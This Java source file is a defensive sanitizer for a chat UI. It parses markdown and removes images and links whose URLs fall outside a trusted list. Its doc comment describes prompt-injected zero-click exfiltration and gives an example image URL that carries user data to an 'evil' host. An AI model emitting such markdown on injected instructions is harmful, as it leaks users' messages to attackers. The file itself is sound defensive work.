package dev.promptinjection.hiddenprompts.domain.service;

import dev.promptinjection.hiddenprompts.domain.model.DomainValidationException;
import org.commonmark.ext.gfm.tables.TablesExtension;
import org.commonmark.node.AbstractVisitor;
import org.commonmark.node.Image;
import org.commonmark.node.Link;
import org.commonmark.node.LinkReferenceDefinition;
import org.commonmark.node.Node;
import org.commonmark.node.Text;
import org.commonmark.parser.Parser;
import org.commonmark.renderer.markdown.MarkdownRenderer;

import java.net.URI;
import java.net.URISyntaxException;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;

/**
 * Removes markdown images and links whose destination is not a trusted location.
 * <p>
 * Why: when a chat UI renders {@code ![img](https://evil/?q=<data>)}, the browser fetches that URL automatically.
 * The model can be told to put the user's message (or anything else) in the query string: zero-click exfiltration.
 * <p>
 * The markdown is PARSED (commonmark AST), never pattern-matched: titles in any quote style, escaped brackets,
 * angle-bracket destinations, reference definitions nested in quotes or lists, images inside links... all end up as
 * {@link Image}, {@link Link} or {@link LinkReferenceDefinition} nodes with a resolved destination. Destinations are
 * compared as parsed URIs (scheme, host, port, path prefix); relative URLs are never trusted.
 *
 * @param trustedLocations absolute URL prefixes, e.g. {@code https://www.roger-ltd.example/}
 */
public record MarkdownLinkSanitizer(List<String> trustedLocations) {

    private static final List<org.commonmark.Extension> EXTENSIONS = List.of(TablesExtension.create());
    private static final Parser PARSER = Parser.builder().extensions(EXTENSIONS).build();
    private static final MarkdownRenderer RENDERER = MarkdownRenderer.builder().extensions(EXTENSIONS).build();

    public MarkdownLinkSanitizer {
        trustedLocations = List.copyOf(trustedLocations);
        trustedLocations.forEach(MarkdownLinkSanitizer::requireAbsolute);
    }

    public Result sanitize(String markdown) {
        Node document = PARSER.parse(markdown == null ? "" : markdown);
        List<String> removed = new ArrayList<>();
        document.accept(new AbstractVisitor() {
            @Override
            public void visit(Image image) {
                if (isTrusted(image.getDestination())) {
                    return;
                }
                removed.add(image.getDestination());
                image.insertBefore(new Text("[image removed]"));
                image.unlink();
            }

            @Override
            public void visit(Link link) {
                visitChildren(link); // sanitise nested images first
                if (isTrusted(link.getDestination())) {
                    return;
                }
                removed.add(link.getDestination());
                if (isAutolink(link)) {
                    link.insertBefore(new Text("[link removed]"));
                    link.unlink();
                    return;
                }
                Node child = link.getFirstChild();
                while (child != null) {
                    Node next = child.getNext();
                    link.insertBefore(child); // keep the link text, drop the destination
                    child = next;
                }
                link.unlink();
            }

            @Override
            public void visit(LinkReferenceDefinition definition) {
                if (!isTrusted(definition.getDestination())) {
                    removed.add(definition.getDestination());
                    definition.unlink();
                }
            }
        });
        String text = removed.isEmpty() ? (markdown == null ? "" : markdown) : RENDERER.render(document);
        return new Result(text, removed);
    }

    /** {@code <https://...>}: the visible text is the URL itself, so keeping the text would keep the URL. */
    private static boolean isAutolink(Link link) {
        return link.getFirstChild() instanceof Text text && link.getFirstChild().getNext() == null
                && text.getLiteral().equals(link.getDestination());
    }

    boolean isTrusted(String destination) {
        URI candidate = parse(destination);
        if (candidate == null || !candidate.isAbsolute() || candidate.getRawUserInfo() != null
                || candidate.getHost() == null || candidate.getRawPath() == null) {
            return false;
        }
        return trustedLocations.stream().map(MarkdownLinkSanitizer::requireAbsolute).anyMatch(trusted ->
                trusted.getScheme().equalsIgnoreCase(candidate.getScheme())
                        && trusted.getHost().equalsIgnoreCase(candidate.getHost())
                        && port(trusted) == port(candidate)
                        && !candidate.getRawPath().contains("..")
                        && candidate.getRawPath().startsWith(trusted.getRawPath()));
    }

    private static URI parse(String destination) {
        if (destination == null || destination.isBlank()) {
            return null;
        }
        try {
            return new URI(destination.strip());
        } catch (URISyntaxException e) {
            return null;
        }
    }

    private static URI requireAbsolute(String location) {
        URI uri = parse(location);
        if (uri == null || !uri.isAbsolute() || uri.getHost() == null) {
            throw new DomainValidationException("trusted location must be an absolute URL: " + location);
        }
        return uri;
    }

    private static int port(URI uri) {
        if (uri.getPort() != -1) {
            return uri.getPort();
        }
        return "https".equals(uri.getScheme().toLowerCase(Locale.ROOT)) ? 443 : 80;
    }

    /**
     * @param text        sanitised markdown
     * @param removedUrls URLs that were stripped (for logging / display)
     */
    public record Result(String text, List<String> removedUrls) {

        public Result {
            removedUrls = List.copyOf(removedUrls);
        }

        public boolean changed() {
            return !removedUrls.isEmpty();
        }
    }
}
